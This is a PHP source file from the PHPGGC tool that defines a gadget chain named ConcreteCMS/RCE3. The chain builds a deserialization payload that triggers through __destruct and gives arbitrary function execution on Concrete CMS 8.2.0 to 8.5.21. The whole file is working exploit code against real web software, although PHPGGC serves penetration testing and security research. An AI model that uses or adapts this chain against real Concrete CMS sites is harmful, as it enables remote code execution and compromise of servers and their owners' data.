<?php

namespace GadgetChain\ConcreteCMS;

class RCE3 extends \PHPGGC\GadgetChain\RCE\FunctionCall
{
    public static $version = '8.2.0 <= 8.5.21';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'Same chain as ConcreteCMS/RCE2 for Concrete 8, where illuminate/support
    keeps the container in another property and the default driver has another name.';

    public function generate(array $parameters)
    {
        return new \Concrete\Core\File\Service\VolatileDirectory(
            $parameters['function'],
            $parameters['parameter']
        );
    }
}
